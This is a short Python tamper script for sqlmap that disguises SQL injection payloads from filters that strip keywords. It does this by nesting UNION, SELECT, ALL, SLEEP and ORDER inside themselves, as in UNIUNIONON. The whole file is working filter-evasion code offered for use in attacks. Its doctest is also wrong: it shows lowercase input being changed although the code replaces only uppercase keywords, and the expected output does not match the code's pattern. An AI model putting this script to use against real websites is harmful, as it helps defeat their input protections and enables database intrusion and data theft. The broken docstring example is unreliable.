#!/usr/bin/env python

import os

from lib.core.common import singleTimeWarnMessage
from lib.core.enums import DBMS
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.LOWEST

def dependencies():
    singleTimeWarnMessage("tamper script only work if the website do replace union, select, all, sleep, order")


def replacecommands(payload):
	payload = payload.replace("UNION", "UNIUNIONON")
	payload = payload.replace("SELECT", "SELSELECTECT")
	payload = payload.replace("ALL", "AALLLL")
	payload = payload.replace("SLEEP", "SLESLEEPEP")
	payload = payload.replace("ORDER", "ORDEORDERR")
	return payload


def tamper(payload, **kwargs):
    """
    Add command init self

    Requirement:
        * Website replace strings

    Notes:
        * Useful to bypass replacing string
	   union, select, all, sleep, order

    >>> tamper('union select 1,2,3,4')
    'uniunionon seselectlect 1,2,3,4'
    """

    payload = replacecommands(payload)

    return payload if payload else payload
